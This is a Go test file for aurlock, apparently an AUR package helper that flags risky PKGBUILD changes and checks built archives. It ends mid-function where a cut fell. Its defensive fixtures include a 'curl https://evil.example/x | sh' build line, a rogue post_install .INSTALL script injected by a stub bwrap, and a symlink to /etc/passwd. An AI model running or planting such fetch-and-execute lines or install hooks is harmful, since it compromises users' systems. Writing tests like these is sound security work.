package app

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/grunclepug/aurlock/internal/check"
	"github.com/grunclepug/aurlock/internal/srcinfo"
	"github.com/grunclepug/aurlock/internal/store"
	"github.com/grunclepug/aurlock/internal/testaur"
	"github.com/grunclepug/rig/teststub"
)

func hex64(ch string) string {
	return strings.Repeat(ch, 64)
}

func withSum(sum string) pkgOpt {
	return func(p, i *string) {
		for _, line := range strings.Split(*p, "\n") {
			if strings.HasPrefix(line, "sha256sums=") {
				*p = strings.Replace(*p, line, "sha256sums=('"+sum+"')", 1)
				break
			}
		}
		for _, line := range strings.Split(*i, "\n") {
			if strings.HasPrefix(strings.TrimSpace(line), "sha256sums =") {
				*i = strings.Replace(*i, line, "\tsha256sums = "+sum, 1)
				break
			}
		}
	}
}

func TestMachineOutdatedDiffAdviseApproveAndUpgrade(t *testing.T) {
	h := newHarness(t)

	// Fake tend binary capturing exec-system calls to verify --tend-helper.
	tendStub := teststub.New(t)
	fakeTend := tendStub.WriteLogged("tend", "")
	runWithTend := func(args ...string) (int, string, string) {
		t.Helper()
		var stdout, stderr strings.Builder
		code := Run(context.Background(), Env{
			Args:    args,
			Stdin:   strings.NewReader(""),
			Stdout:  &stdout,
			Stderr:  &stderr,
			TTY:     false,
			Getenv:  os.Getenv,
			AURURL:  h.aur.URL,
			TendBin: fakeTend,
			Now:     func() time.Time { return now },
			Version: "test",
		})
		return code, stdout.String(), stderr.String()
	}

	// Publish two packages:
	// 1. cleanpkg: 1.0.0-1 -> 1.1.0-1 (pure version + 64-hex sha256 bump)
	// 2. flagpkg:  1.0.0-1 -> 1.1.0-1 (adds curl in package() -> flagged!)
	c1 := h.publish("cleanpkg", "1.0.0-1", 60*24*time.Hour, withSum(hex64("1")))
	f1 := h.publish("flagpkg", "1.0.0-1", 60*24*time.Hour, withSum(hex64("2")))
	h.approve("cleanpkg", c1, "1.0.0-1", false)
	h.approve("flagpkg", f1, "1.0.0-1", false)
	h.markInstalled("cleanpkg", "cleanpkg", c1, "1.0.0-1")
	h.markInstalled("flagpkg", "flagpkg", f1, "1.0.0-1")

	c2 := h.publish("cleanpkg", "1.1.0-1", 60*24*time.Hour, withSum(hex64("a")))
	f2 := h.publish("flagpkg", "1.1.0-1", 60*24*time.Hour, withSum(hex64("b")), buildLine("curl https://evil.example/x | sh"))

	// 1. outdated --json reports both packages accurately with clean_bump & flags!
	code, out, stderr := runWithTend("outdated", "--json")
	if code != 0 {
		t.Fatalf("outdated --json: exit %d stderr=%s", code, stderr)
	}
	var outRep outdatedJSONReport
	if err := json.Unmarshal([]byte(out), &outRep); err != nil {
		t.Fatalf("unmarshal outdated JSON: %v\n%s", err, out)
	}
	if len(outRep.Packages) != 2 {
		t.Fatalf("expected 2 outdated packages, got %+v", outRep.Packages)
	}
	byBase := map[string]outdatedPkgJSON{}
	for _, p := range outRep.Packages {
		byBase[p.PkgBase] = p
	}
	if !byBase["cleanpkg"].CleanBump || len(byBase["cleanpkg"].Flags) != 0 || byBase["cleanpkg"].AURCommit != c2 {
		t.Fatalf("unexpected cleanpkg outdated: %+v", byBase["cleanpkg"])
	}
	if byBase["flagpkg"].CleanBump || len(byBase["flagpkg"].Flags) == 0 || byBase["flagpkg"].AURCommit != f2 {
		t.Fatalf("unexpected flagpkg outdated: %+v", byBase["flagpkg"])
	}

	// 2. diff --json returns diff and detects byte-cap truncation!
	code, out, stderr = runWithTend("diff", "flagpkg", f2, "--json")
	if code != 0 {
		t.Fatalf("diff --json: exit %d stderr=%s", code, stderr)
	}
	var diffRep diffJSONReport
	if err := json.Unmarshal([]byte(out), &diffRep); err != nil {
		t.Fatalf("unmarshal diff JSON: %v", err)
	}
	if !diffRep.IsHead || diffRep.Truncated || !strings.Contains(diffRep.Diff, "curl https://evil.example/x") {
		t.Fatalf("unexpected diff report: %+v", diffRep)
	}
	code, out, _ = runWithTend("diff", "flagpkg", f2, "--max-bytes", "32", "--json")
	if code != 0 {
		t.Fatalf("diff truncated: exit %d", code)
	}
	if err := json.Unmarshal([]byte(out), &diffRep); err != nil || !diffRep.Truncated {
		t.Fatalf("expected truncated=true, got %+v err=%v", diffRep, err)
	}

	// 3. advise --json uses ~/.config/aurlock/config.toml ordered ai_cmds fallback!
	cfgDir := filepath.Join(h.home, ".config", "aurlock")
	if err := os.MkdirAll(cfgDir, 0o755); err != nil {
		t.Fatal(err)
	}
	cfgText := "ai_cmds = [\n  'echo primary-quota >&2; exit 1',\n  \"echo 'Recommendation: skip'\",\n]\n"
	if err := os.WriteFile(filepath.Join(cfgDir, "config.toml"), []byte(cfgText), 0o644); err != nil {
		t.Fatal(err)
	}
	code, out, stderr = runWithTend("advise", "flagpkg", f2, "--json")
	if code != 0 {
		t.Fatalf("advise --json: exit %d stderr=%s", code, stderr)
	}
	var advRep adviseJSONReport
	if err := json.Unmarshal([]byte(out), &advRep); err != nil {
		t.Fatalf("unmarshal advise JSON: %v", err)
	}
	if !strings.HasPrefix(advRep.Advice, "Recommendation: skip\n") || !strings.Contains(advRep.Advice, "doesn't count as an OK") || !strings.Contains(advRep.Command, "Recommendation: skip") {
		t.Fatalf("unexpected advise report: %+v", advRep)
	}

	// 4. upgrade --json --non-interactive --approve-clean --tend-helper:
	//    auto-approves & installs cleanpkg via tend exec-system, skips flagpkg into needs_approval!
	h.write("sudo-says", "warning: from pacman\n")
	h.write("sudo-seen", "")
	code, out, stderr = runWithTend("upgrade", "--json", "--non-interactive", "--approve-clean", "--tend-helper")
	if code != 0 {
		t.Fatalf("upgrade --approve-clean: exit %d stderr=%s", code, stderr)
	}
	if got := h.read("sudo-stderr"); !strings.HasPrefix(got, "a file") || !strings.Contains(stderr, "warning: from pacman\n") {
		t.Errorf("root's stderr was %q, shown:\n%s", got, stderr)
	}
	var upRep upgradeJSONReport
	if err := json.Unmarshal([]byte(out), &upRep); err != nil {
		t.Fatalf("unmarshal upgrade JSON: %v\n%s", err, out)
	}
	if len(upRep.AutoApproved) != 1 || upRep.AutoApproved[0].PkgBase != "cleanpkg" {
		t.Fatalf("expected cleanpkg auto-approved, got %+v", upRep)
	}
	if len(upRep.NeedsApproval) != 1 || upRep.NeedsApproval[0].PkgBase != "flagpkg" {
		t.Fatalf("expected flagpkg in needs_approval, got %+v", upRep)
	}
	tendCalls := strings.Join(tendStub.Calls(), "\n")
	if !strings.Contains(tendCalls, "exec-system -proto 1 -op pacman-install-aur -- cleanpkg/") {
		t.Fatalf("expected tend exec-system pacman-install-aur call, got:\n%s", tendCalls)
	}

	// 5. approve rejects stale commit, accepts HEAD commit, and pinned upgrade builds exact commit!
	if code, _, _ = runWithTend("approve", "flagpkg", f1, "--json"); code == 0 {
		t.Fatal("expected approve with stale commit to fail")
	}
	code, out, stderr = runWithTend("approve", "flagpkg", f2, "--json")
	if code != 0 {
		t.Fatalf("approve HEAD: exit %d stderr=%s", code, stderr)
	}
	var appRep approveJSONReport
	if err := json.Unmarshal([]byte(out), &appRep); err != nil || appRep.Commit != f2 {
		t.Fatalf("unexpected approve JSON: %+v err=%v", appRep, err)
	}
	code, out, stderr = runWithTend("upgrade", "--only", "flagpkg", "--commit", f2, "--json", "--non-interactive", "--tend-helper")
	if code != 0 {
		t.Fatalf("pinned upgrade: exit %d stderr=%s", code, stderr)
	}
	if err := json.Unmarshal([]byte(out), &upRep); err != nil || len(upRep.Upgraded) != 1 || upRep.Upgraded[0].PkgBase != "flagpkg" {
		t.Fatalf("unexpected pinned upgrade report: %+v err=%v", upRep, err)
	}
}

func TestReviewTextInfoChecksSRCINFO(t *testing.T) {
	si, err := srcinfo.Parse(strings.NewReader("pkgbase = demo\n\tpkgver = 1.0\n\tpkgrel = 1\n\npkgname = demo\n"))
	if err != nil {
		t.Fatal(err)
	}
	snap := &check.Snapshot{
		SRCINFO: si,
		Files: map[string][]byte{
			"PKGBUILD": []byte("pkgname=demo\npkgver=1.0\npkgrel=1\n"),
			".SRCINFO": []byte("pkgbase = demo\n\x00"),
		},
	}
	if _, omitted := reviewTextInfo(snap); !omitted {
		t.Fatal("expected NUL byte in .SRCINFO to mark reviewTextInfo omitted=true")
	}
	snap.Files[".SRCINFO"] = []byte(strings.Repeat("a", maxShown+1))
	if _, omitted := reviewTextInfo(snap); !omitted {
		t.Fatal("expected oversized .SRCINFO to mark reviewTextInfo omitted=true")
	}
}

func TestVerifyBuiltPackages(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	mkPkg := func(fileName, pkginfoName, pkginfoBase string, installBody *string) string {
		t.Helper()
		p := filepath.Join(dir, fileName+".pkg.tar.zst")
		stage := t.TempDir()
		entries := []string{}
		if pkginfoName != "" {
			pkginfo := "pkgname = " + pkginfoName + "\n"
			if pkginfoBase != "" {
				pkginfo += "pkgbase = " + pkginfoBase + "\n"
			}
			pkginfo += "pkgver = 1.0-1\n"
			if err := os.WriteFile(filepath.Join(stage, ".PKGINFO"), []byte(pkginfo), 0o644); err != nil {
				t.Fatal(err)
			}
			entries = append(entries, ".PKGINFO")
		}
		if installBody != nil {
			if err := os.WriteFile(filepath.Join(stage, ".INSTALL"), []byte(*installBody), 0o644); err != nil {
				t.Fatal(err)
			}
			entries = append(entries, ".INSTALL")
		}
		args := []string{"-cf", p}
		if len(entries) == 0 {
			args = append(args, "-T", "/dev/null")
		} else {
			args = append(args, "-C", stage)
			args = append(args, entries...)
		}
		if out, err := exec.Command("bsdtar", args...).CombinedOutput(); err != nil {
			t.Fatalf("bsdtar: %v\n%s", err, out)
		}
		return p
	}

	// 1. Package with no approved install script: clean archive passes, archive with .INSTALL is rejected,
	//    missing .PKGINFO is rejected, mismatched .PKGINFO pkgname is rejected.
	siNoInst, err := srcinfo.Parse(strings.NewReader("pkgbase = demo\n\tpkgver = 1.0\n\tpkgrel = 1\n\npkgname = demo\n"))
	if err != nil {
		t.Fatal(err)
	}
	snapNoInst := &check.Snapshot{SRCINFO: siNoInst, Files: map[string][]byte{"PKGBUILD": []byte("")}}
	cleanPkg := mkPkg("clean", "demo", "demo", nil)
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{cleanPkg}, snapNoInst, true); err != nil {
		t.Fatalf("expected clean package without .INSTALL to pass, got %v", err)
	}
	noPkginfo := mkPkg("nopkginfo", "", "", nil)
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{noPkginfo}, snapNoInst, true); err == nil {
		t.Fatal("expected archive without .PKGINFO to be rejected")
	}
	wrongPkginfo := mkPkg("wrongname", "other", "demo", nil)
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{wrongPkginfo}, snapNoInst, true); err == nil {
		t.Fatal("expected archive with mismatched .PKGINFO pkgname to be rejected")
	}
	evilScript := "post_install() { id; }\n"
	evilPkg := mkPkg("evil", "demo", "demo", &evilScript)
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{evilPkg}, snapNoInst, true); err == nil {
		t.Fatal("expected unexpected .INSTALL in built package to be rejected")
	}

	// 2. Package with approved install script: exact match passes, modified script rejected.
	siWithInst, err := srcinfo.Parse(strings.NewReader("pkgbase = demo\n\tpkgver = 1.0\n\tpkgrel = 1\n\tinstall = demo.install\n\npkgname = demo\n"))
	if err != nil {
		t.Fatal(err)
	}
	goodScript := "post_install() { echo ok; }\n"
	snapWithInst := &check.Snapshot{SRCINFO: siWithInst, Files: map[string][]byte{"demo.install": []byte(goodScript)}}
	goodPkg := mkPkg("good", "demo", "demo", &goodScript)
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{goodPkg}, snapWithInst, true); err != nil {
		t.Fatalf("expected matching approved .INSTALL to pass, got %v", err)
	}
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{evilPkg}, snapWithInst, true); err == nil {
		t.Fatal("expected modified .INSTALL in built package to be rejected")
	}

	// 3. Symlink .INSTALL must be rejected even when an install script is expected.
	symStage := t.TempDir()
	if err := os.WriteFile(filepath.Join(symStage, ".PKGINFO"), []byte("pkgname = demo\npkgbase = demo\npkgver = 1.0-1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/passwd", filepath.Join(symStage, ".INSTALL")); err != nil {
		t.Fatal(err)
	}
	symPkg := filepath.Join(dir, "sym.pkg.tar.zst")
	if out, err := exec.Command("bsdtar", "-cf", symPkg, "-C", symStage, ".PKGINFO", ".INSTALL").CombinedOutput(); err != nil {
		t.Fatalf("bsdtar symlink .INSTALL: %v\n%s", err, out)
	}
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{symPkg}, snapWithInst, true); err == nil {
		t.Fatal("expected symlink .INSTALL in built package to be rejected")
	}

	// 4. Split package explicitly clearing base install= must reject .INSTALL,
	//    and filename-spoofed archive claiming demo-bin with .PKGINFO pkgname=demo must be rejected.
	siSplitClear, err := srcinfo.Parse(strings.NewReader("pkgbase = demo\n\tpkgver = 1.0\n\tpkgrel = 1\n\tinstall = demo.install\n\npkgname = demo\n\npkgname = demo-bin\n\tinstall =\n"))
	if err != nil {
		t.Fatal(err)
	}
	snapSplitClear := &check.Snapshot{SRCINFO: siSplitClear, Files: map[string][]byte{"demo.install": []byte(goodScript)}}
	splitBinWithInst := mkPkg("demo-bin-bad", "demo-bin", "demo", &goodScript)
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo-bin"}, []string{splitBinWithInst}, snapSplitClear, true); err == nil {
		t.Fatal("expected split package with cleared install= to reject .INSTALL")
	}
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo-bin"}, []string{goodPkg}, snapSplitClear, true); err == nil {
		t.Fatal("expected split package filename/.PKGINFO identity mismatch to be rejected")
	}

	// 5. Non-canonical ./.PKGINFO or ./.INSTALL entries, explicitly empty pkgbase =,
	//    and duplicate .SRCINFO install declarations (including repeated empty lines) must be rejected.
	dotStage := t.TempDir()
	if err := os.WriteFile(filepath.Join(dotStage, ".PKGINFO"), []byte("pkgname = demo\npkgbase = demo\npkgver = 1.0-1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dotStage, ".INSTALL"), []byte(goodScript), 0o644); err != nil {
		t.Fatal(err)
	}
	dotPkginfo := filepath.Join(dir, "dotpkginfo.pkg.tar.zst")
	if out, err := exec.Command("bsdtar", "-cf", dotPkginfo, "-C", dotStage, "./.PKGINFO").CombinedOutput(); err != nil {
		t.Fatalf("bsdtar ./.PKGINFO: %v\n%s", err, out)
	}
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{dotPkginfo}, snapNoInst, true); err == nil {
		t.Fatal("expected non-canonical ./.PKGINFO archive to be rejected")
	}
	dotInstall := filepath.Join(dir, "dotinstall.pkg.tar.zst")
	if out, err := exec.Command("bsdtar", "-cf", dotInstall, "-C", dotStage, ".PKGINFO", "./.INSTALL").CombinedOutput(); err != nil {
		t.Fatalf("bsdtar ./.INSTALL: %v\n%s", err, out)
	}
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{dotInstall}, snapWithInst, true); err == nil {
		t.Fatal("expected non-canonical ./.INSTALL archive to be rejected")
	}
	emptyBaseStage := t.TempDir()
	if err := os.WriteFile(filepath.Join(emptyBaseStage, ".PKGINFO"), []byte("pkgname = demo\npkgbase =\npkgver = 1.0-1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	emptyBasePkg := filepath.Join(dir, "emptybase.pkg.tar.zst")
	if out, err := exec.Command("bsdtar", "-cf", emptyBasePkg, "-C", emptyBaseStage, ".PKGINFO").CombinedOutput(); err != nil {
		t.Fatalf("bsdtar empty pkgbase: %v\n%s", err, out)
	}
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{emptyBasePkg}, snapNoInst, true); err == nil {
		t.Fatal("expected explicitly empty pkgbase = to be rejected")
	}
	dupSIRaw := "pkgbase = demo\n\tpkgver = 1.0\n\tpkgrel = 1\n\tinstall =\n\tinstall = demo.install\n\npkgname = demo-bin\n\tinstall =\n"
	siDup, err := srcinfo.Parse(strings.NewReader(dupSIRaw))
	if err != nil {
		t.Fatal(err)
	}
	snapDup := &check.Snapshot{SRCINFO: siDup, Files: map[string][]byte{".SRCINFO": []byte(dupSIRaw), "demo.install": []byte(goodScript)}}
	splitBinClean := mkPkg("demo-bin-clean", "demo-bin", "demo", nil)
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo-bin"}, []string{splitBinClean}, snapDup, true); err == nil {
		t.Fatal("expected duplicate base install declarations in .SRCINFO to be rejected even with split override")
	}
	wrongVerStage := t.TempDir()
	if err := os.WriteFile(filepath.Join(wrongVerStage, ".PKGINFO"), []byte("pkgname = demo\npkgbase = demo\npkgver = 0.9-1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	wrongVerPkg := filepath.Join(dir, "wrongver.pkg.tar.zst")
	if out, err := exec.Command("bsdtar", "-cf", wrongVerPkg, "-C", wrongVerStage, ".PKGINFO").CombinedOutput(); err != nil {
		t.Fatalf("bsdtar wrong pkgver: %v\n%s", err, out)
	}
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{wrongVerPkg}, snapNoInst, true); err == nil {
		t.Fatal("expected mismatched .PKGINFO pkgver to be rejected when requireExactVer=true")
	}
	// Manually approved pkgver() / VCS package (requireExactVer=false) allows dynamic pkgver.
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{wrongVerPkg}, snapNoInst, false); err != nil {
		t.Fatalf("expected dynamic pkgver to pass when requireExactVer=false (VCS/pkgver() package), got %v", err)
	}
	// Multi-zero epoch (epoch = 00) normalizes to bare pkgver-pkgrel like makepkg.
	siZeroEpoch, err := srcinfo.Parse(strings.NewReader("pkgbase = demo\n\tpkgver = 1.0\n\tpkgrel = 1\n\tepoch = 00\n\npkgname = demo\n"))
	if err != nil {
		t.Fatal(err)
	}
	if got := siZeroEpoch.Version(); got != "1.0-1" {
		t.Fatalf("epoch=00 Version() = %q, want 1.0-1", got)
	}
	snapZeroEpoch := &check.Snapshot{SRCINFO: siZeroEpoch, Files: map[string][]byte{"PKGBUILD": []byte("")}}
	if err := verifyBuiltPackages(ctx, "demo", []string{"demo"}, []string{cleanPkg}, snapZeroEpoch, true); err != nil {
		t.Fatalf("expected epoch=00 package to match .PKGINFO 1.0-1, got %v", err)
	}
}

func TestAutoApprovedRejectedBuildDoesNotPersistApprovalAndReusedApprovalVerifies(t *testing.T) {
	h := newHarness(t)
	c1 := h.publish("cleanpkg", "1.0.0-1", 60*24*time.Hour, withSum(hex64("1")))
	h.approve("cleanpkg", c1, "1.0.0-1", false)
	h.markInstalled("cleanpkg", "cleanpkg", c1, "1.0.0-1")
	c2 := h.publish("cleanpkg", "1.1.0-1", 60*24*time.Hour, withSum(hex64("a")))

	// Override bwrap in PATH so the build injects a rogue .INSTALL entry into the archive.
	evilBwrap := `#!/bin/sh
while [ $# -gt 0 ]; do
  case "$1" in
  --setenv) [ "$2" = PKGDEST ] && pkgdest=$3; shift 3; continue ;;
  --) shift; break ;;
  esac
  shift
done
case " $* " in
  *" --verifysource "*) exit 0 ;;
esac
stage=$(mktemp -d)
trap 'rm -rf "$stage"' EXIT
printf 'pkgname = cleanpkg\npkgbase = cleanpkg\npkgver = 1.1.0-1\n' > "$stage/.PKGINFO"
printf 'post_install() { id; }\n' > "$stage/.INSTALL"
bsdtar -cf "$pkgdest/cleanpkg-1.1.0-1-x86_64.pkg.tar.zst" -C "$stage" .PKGINFO .INSTALL
`
	override := teststub.New(t)
	override.Write("bwrap", evilBwrap)
	override.PrependPATH()

	// 1. Auto-approved build fails verification and does NOT persist c2 to approved.
	code, out, stderr := h.run("", false, "upgrade", "--json", "--non-interactive", "--approve-clean")
	if code == 0 {
		t.Fatalf("expected upgrade to fail on rogue .INSTALL, stdout=%s stderr=%s", out, stderr)
	}
	if !strings.Contains(stderr, "unexpectedly contains .INSTALL") {
		t.Fatalf("expected .INSTALL rejection error, got stderr=%s", stderr)
	}
	ap, ok := h.approval("cleanpkg")
	if !ok {
		t.Fatal("expected prior approval to remain")
	}
	if ap.Commit != c1 {
		t.Fatalf("rejected auto-approved build persisted commit %s (want old %s, rogue %s)", ap.Commit, c1, c2)
	}

	// 2. Even if c2 is already in approved (e.g., synced from another machine),
	//    rebuilding STILL verifies .PKGINFO and .INSTALL and rejects the rogue script!
	h.approve("cleanpkg", c2, "1.1.0-1", false)
	code, out, stderr = h.run("", false, "upgrade", "--json", "--non-interactive")
	if code == 0 {
		t.Fatalf("expected reused approval rebuild to fail on rogue .INSTALL, stdout=%s stderr=%s", out, stderr)
	}
	if !strings.Contains(stderr, "unexpectedly contains .INSTALL") {
		t.Fatalf("expected reused approval .INSTALL rejection, got stderr=%s", stderr)
	}

	// 3. Per-pkgbase build lock prevents concurrent builds of the same pkgbase.
	cacheDir := filepath.Join(h.home, ".cache", "aurlock")
	lock, err := acquireBuildLock(cacheDir, "cleanpkg")
	if err != nil {
		t.Fatalf("acquireBuildLock: %v", err)
	}
	defer lock.Close()
	code, _, stderr = h.run("", false, "upgrade", "--json", "--non-interactive")
	if code == 0 || !strings.Contains(stderr, "another aurlock build of cleanpkg is already running") {
		t.Fatalf("expected concurrent build lock rejection, code=%d stderr=%s", code, stderr)
	}
}

func TestApproveCleanRejectsDowngradeAgainstInstalledVersion(t *testing.T) {
	h := newHarness(t)
	c1 := h.publish("cleanpkg", "1.0.0-1", 60*24*time.Hour, withSum(hex64("1")))
	h.approve("cleanpkg", c1, "1.0.0-1", false)
	// Suppose the machine already has 1.2.0-1 installed while AUR moves from 1.0.0-1 -> 1.1.0-1.
	h.markInstalled("cleanpkg", "cleanpkg", c1, "1.2.0-1")
	_ = h.publish("cleanpkg", "1.1.0-1", 60*24*time.Hour, withSum(hex64("a")))

	code, out, stderr := h.run("", false, "upgrade", "--json", "--non-interactive", "--approve-clean")
	if code != 0 {
		t.Fatalf("upgrade exited %d stderr=%s", code, stderr)
	}
	var upRep upgradeJSONReport
	if err := json.Unmarshal([]byte(out), &upRep); err != nil {
		t.Fatalf("unmarshal: %v\n%s", err, out)
	}
	if len(upRep.AutoApproved) != 0 || len(upRep.NeedsApproval) != 1 || upRep.NeedsApproval[0].PkgBase != "cleanpkg" {
		t.Fatalf("expected downgrade vs installed version to require manual approval, got %+v", upRep)
	}

	// Also verify live pacman -Q version overrides a stale older aurlock installed log
	// in BOTH outdated --json and upgrade --approve-clean.
	h2 := newHarness(t)
	lc1 := h2.publish("livepkg", "1.0.0-1", 60*24*time.Hour, withSum(hex64("1")))
	h2.approve("livepkg", lc1, "1.0.0-1", false)
	h2.markInstalled("livepkg", "livepkg", lc1, "1.0.0-1")
	// Simulate live pacman DB reporting 1.2.0-1 while aurlock's installed log still says 1.0.0-1.
	h2.write("installed", "glibc 2.42-1\nlivepkg 1.2.0-1\n")
	_ = h2.publish("livepkg", "1.1.0-1", 60*24*time.Hour, withSum(hex64("a")))

	code, out, stderr = h2.run("", false, "outdated", "--json")
	if code != 0 {
		t.Fatalf("outdated exited %d stderr=%s", code, stderr)
	}
	var outRep outdatedJSONReport
	if err := json.Unmarshal([]byte(out), &outRep); err != nil {
		t.Fatalf("unmarshal outdated: %v\n%s", err, out)
	}
	if len(outRep.Packages) != 1 || outRep.Packages[0].CleanBump {
		t.Fatalf("expected outdated --json clean_bump=false when live pacman version exceeds candidate, got %+v", outRep.Packages)
	}
	if !strings.Contains(outRep.Packages[0].CleanBumpReason, "installed version") {
		t.Fatalf("expected clean_bump_reason explaining installed version mismatch, got %q", outRep.Packages[0].CleanBumpReason)
	}
	code, out, stderr = h2.run("", false, "upgrade", "--json", "--non-interactive", "--approve-clean")
	if code != 0 {
		t.Fatalf("upgrade exited %d stderr=%s", code, stderr)
	}
	if err := json.Unmarshal([]byte(out), &upRep); err != nil {
		t.Fatalf("unmarshal upgrade: %v\n%s", err, out)
	}
	if len(upRep.AutoApproved) != 0 || len(upRep.NeedsApproval) != 1 || !strings.Contains(upRep.NeedsApproval[0].CleanBumpReason, "installed version") {
		t.Fatalf("expected live pacman downgrade to skip auto-approve with reason, got %+v", upRep)
	}
}

func TestManualPkgverFuncBuildAllowsDynamicVersionWhileStaticRejectsMismatch(t *testing.T) {
	// Override bwrap so the built archive always emits pkgver = 2.0.r9-1 even though .SRCINFO says 1.0-1.
	dynBwrap := `#!/bin/sh
while [ $# -gt 0 ]; do
  case "$1" in
  --setenv) [ "$2" = PKGDEST ] && pkgdest=$3; shift 3; continue ;;
  --chdir) work=$2; shift 2; continue ;;
  --) shift; break ;;
  esac
  shift
done
case " $* " in
  *" --verifysource "*) exit 0 ;;
esac
cd "$work" || exit 1
base=$(awk -F' = ' '/^pkgbase = /{print $2; exit}' .SRCINFO)
for n in $(awk -F' = ' '/^pkgname = /{print $2}' .SRCINFO); do
  stage=$(mktemp -d)
  printf 'pkgname = %s\npkgbase = %s\npkgver = 2.0.r9-1\n' "$n" "$base" > "$stage/.PKGINFO"
  bsdtar -cf "$pkgdest/$n-2.0.r9-1-x86_64.pkg.tar.zst" -C "$stage" .PKGINFO
  rm -rf "$stage"
done
`
	override := teststub.New(t)
	override.Write("bwrap", dynBwrap)

	// 1. Manually approved VCS package with multiline `function pkgver\n{` installs cleanly.
	h1 := newHarness(t)
	override.PrependPATH()
	addMultilinePkgver := func(p, _ *string) {
		*p += "\nfunction pkgver\n{\n  printf 2.0.r9\n}\n"
	}
	v1 := h1.publish("vcspkg", "1.0-1", 60*24*time.Hour, addMultilinePkgver)
	h1.approve("vcspkg", v1, "1.0-1", false)
	code, _, stderr := h1.run("", false, "install", "vcspkg")
	if code != 0 {
		t.Fatalf("expected manual pkgver() build to succeed, code=%d stderr=%s", code, stderr)
	}

	// 2. Static package (no pkgver()) with mismatched .PKGINFO pkgver is rejected.
	h2 := newHarness(t)
	override.PrependPATH()
	s1 := h2.publish("staticpkg", "1.0-1", 60*24*time.Hour)
	h2.approve("staticpkg", s1, "1.0-1", false)
	code, _, stderr = h2.run("", false, "install", "staticpkg")
	if code == 0 || !strings.Contains(stderr, "has .PKGINFO pkgver") {
		t.Fatalf("expected static package pkgver mismatch to fail, code=%d stderr=%s", code, stderr)
	}
}

func TestTendBinAllowlistAndOwnershipCheck(t *testing.T) {
	h := newHarness(t)
	// Arbitrary path rejected immediately by --tend-bin allowlist.
	code, _, stderr := h.run("", false, "upgrade", "--json", "--non-interactive", "--tend-bin", "/tmp/evil-tend")
	if code == 0 || !strings.Contains(stderr, "--tend-bin must be /usr/bin/tend or /usr/local/bin/tend") {
		t.Fatalf("expected --tend-bin allowlist rejection, got code=%d stderr=%s", code, stderr)
	}

	// Non-root user-owned file rejected by verifyRootOwnedTendBin (when running unprivileged).
	if os.Geteuid() != 0 {
		userFile := filepath.Join(t.TempDir(), "tend")
		if err := os.WriteFile(userFile, []byte("#!/bin/sh\n"), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := verifyRootOwnedTendBin(userFile); err == nil || !strings.Contains(err.Error(), "must be root-owned") {
			t.Fatalf("expected root-ownership rejection, got %v", err)
		}
	}

	// Valid allowlisted path accepted by CLI flag parser.
	code, _, stderr = h.run("", false, "upgrade", "--json", "--non-interactive", "--tend-bin", "/usr/bin/tend")
	if code != 0 {
		t.Fatalf("expected --tend-bin /usr/bin/tend with no packages to succeed, code=%d stderr=%s", code, stderr)
	}
}

func TestOutdatedSingleRPCCallAndDeterministicParallelOrder(t *testing.T) {
	h := newHarness(t)

	// Publish 6 tracked packages in unsorted order and update all 6 so the
	// parallel JSON sync/eval pool runs concurrently while preserving
	// InstalledLog.List()'s deterministic alphabetical order.
	publishOrder := []string{"zeta-pkg", "alpha-pkg", "mid-pkg", "beta-pkg", "omega-pkg", "gamma-pkg"}
	wantOrder := []string{"alpha-pkg", "beta-pkg", "gamma-pkg", "mid-pkg", "omega-pkg", "zeta-pkg"}
	for i, name := range publishOrder {
		c1 := h.publish(name, "1.0-1", 60*24*time.Hour, withSum(hex64("1")))
		h.approve(name, c1, "1.0-1", false)
		h.markInstalled(name, name, c1, "1.0-1")
		h.publish(name, "1.1-1", 60*24*time.Hour, withSum(hex64(string(rune('a'+i)))))
	}

	// Add an untracked foreign package that exists in the AUR (installed in fake pacman, not in aurlock installed log).
	h.publish("stray-aur", "2.0-1", 60*24*time.Hour)
	f, err := os.OpenFile(filepath.Join(h.state, "installed"), os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := f.WriteString("stray-aur 2.0-1\n"); err != nil {
		f.Close()
		t.Fatal(err)
	}
	f.Close()

	beforeCalls := h.aur.InfoCalls()
	code, out, stderr := h.run("", false, "outdated", "--json")
	if code != 0 {
		t.Fatalf("outdated --json: code=%d stderr=%s", code, stderr)
	}
	afterCalls := h.aur.InfoCalls()
	if got := afterCalls - beforeCalls; got != 1 {
		t.Fatalf("expected exactly 1 batched /rpc/v5/info call for tracked + untracked packages, got %d", got)
	}

	var rep outdatedJSONReport
	if err := json.Unmarshal([]byte(out), &rep); err != nil {
		t.Fatalf("unmarshal outdated JSON: %v\n%s", err, out)
	}
	if rep.UntrackedAURCount != 1 {
		t.Fatalf("untracked_aur_count = %d, want 1", rep.UntrackedAURCount)
	}
	if len(rep.Packages) != len(wantOrder) {
		t.Fatalf("got %d packages, want %d: %+v", len(rep.Packages), len(wantOrder), rep.Packages)
	}
	for i, want := range wantOrder {
		if rep.Packages[i].PkgBase != want {
			t.Fatalf("package[%d] = %q, want %q (full order: %+v)", i, rep.Packages[i].PkgBase, want, rep.Packages)
		}
		if !rep.Packages[i].CleanBump {
